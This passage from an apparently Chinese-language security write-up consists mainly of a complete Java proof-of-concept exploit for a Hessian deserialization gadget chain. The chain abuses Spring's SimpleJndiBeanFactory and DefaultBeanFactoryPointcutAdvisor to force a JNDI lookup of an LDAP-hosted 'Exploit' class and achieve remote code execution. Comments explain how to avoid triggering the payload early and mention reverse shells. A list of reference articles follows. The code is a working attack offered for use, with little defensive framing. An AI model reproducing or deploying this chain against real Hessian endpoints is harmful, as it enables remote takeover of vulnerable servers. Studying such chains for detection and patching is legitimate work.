#### poc

```java
import com.caucho.hessian.io.Hessian2Input;
import com.caucho.hessian.io.Hessian2Output;
import org.springframework.aop.support.DefaultBeanFactoryPointcutAdvisor;
import org.springframework.jndi.support.SimpleJndiBeanFactory;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.*;
import java.util.HashMap;

public class Main {
    public static void main(String[] args) throws Exception {
        String url = "ldap://127.0.0.1:1389/Exploit";

        //获取SimpleJndiBeanFactory对象
        SimpleJndiBeanFactory beanFactory = new SimpleJndiBeanFactory();
        beanFactory.setShareableResources(url);  //修改属性，满足if的需要

        DefaultBeanFactoryPointcutAdvisor defaultBeanFactoryPointcutAdvisor = new DefaultBeanFactoryPointcutAdvisor();
        defaultBeanFactoryPointcutAdvisor.setBeanFactory(beanFactory);
        defaultBeanFactoryPointcutAdvisor.setAdviceBeanName(url);  //修改属性，满足if的需要

        HashMap map = makeMap(new DefaultBeanFactoryPointcutAdvisor(),defaultBeanFactoryPointcutAdvisor);

        byte[] payload = Hessian2_serialize(map);
        Hessian2_unserialize(payload);
    }

    //hashmap的put实际上就是，防止提前调用hashcode()
    public static HashMap<Object, Object> makeMap (Object v1, Object v2 ) throws Exception {
        HashMap<Object, Object> map = new HashMap<>();
        // 这里是在通过反射添加map的元素，而非put添加元素，因为put添加元素会导致在put的时候就会触发RCE，
        // 一方面会导致报错异常退出，代码走不到序列化那里；另一方面如果是命令执行是反弹shell，还可能会导致反弹的是自己的shell而非受害者的shell
        setValue(map, "size", 2); //设置size为2，就代表着有两组
        Class<?> nodeC;
        try {
            nodeC = Class.forName("java.util.HashMap$Node");
        }
        catch ( ClassNotFoundException e ) {
            nodeC = Class.forName("java.util.HashMap$Entry");
        }
        Constructor<?> nodeCons = nodeC.getDeclaredConstructor(int.class, Object.class, Object.class, nodeC);
        nodeCons.setAccessible(true);

        Object tbl = Array.newInstance(nodeC, 2);
        Array.set(tbl, 0, nodeCons.newInstance(0, v1, v1, null));
        Array.set(tbl, 1, nodeCons.newInstance(0, v2, v2, null));
        setValue(map, "table", tbl);
        return map;
    }

    //反射改值
    public static void setValue(Object obj, String name, Object value) throws Exception{
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    //hessian依赖的序列化
    public static byte[] Hessian2_serialize(Object o) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        Hessian2Output hessian2Output = new Hessian2Output(baos);
        hessian2Output.getSerializerFactory().setAllowNonSerializable(true);
        hessian2Output.writeObject(o);
        hessian2Output.flush();
        return baos.toByteArray();
    }

    //hessian依赖的反序列化
    public static Object Hessian2_unserialize(byte[] bytes) throws IOException {
        ByteArrayInputStream bais = new ByteArrayInputStream(bytes);
        Hessian2Input hessian2Input = new Hessian2Input(bais);
        Object o = hessian2Input.readObject();
        return o;
    }
}
```

![13](./images/42.webp)

参考文章：

<https://goodapple.top/archives/1193>

<https://cloud.tencent.com/developer/article/2318125>

<https://su18.org/post/hessian/>

<https://justdoittt.top/2024/03/13/Hessian%E6%BC%8F%E6%B4%9E%E6%80%BB%E7%BB%93/>

<https://blog.csdn.net/uuzeray/article/details/136818156>
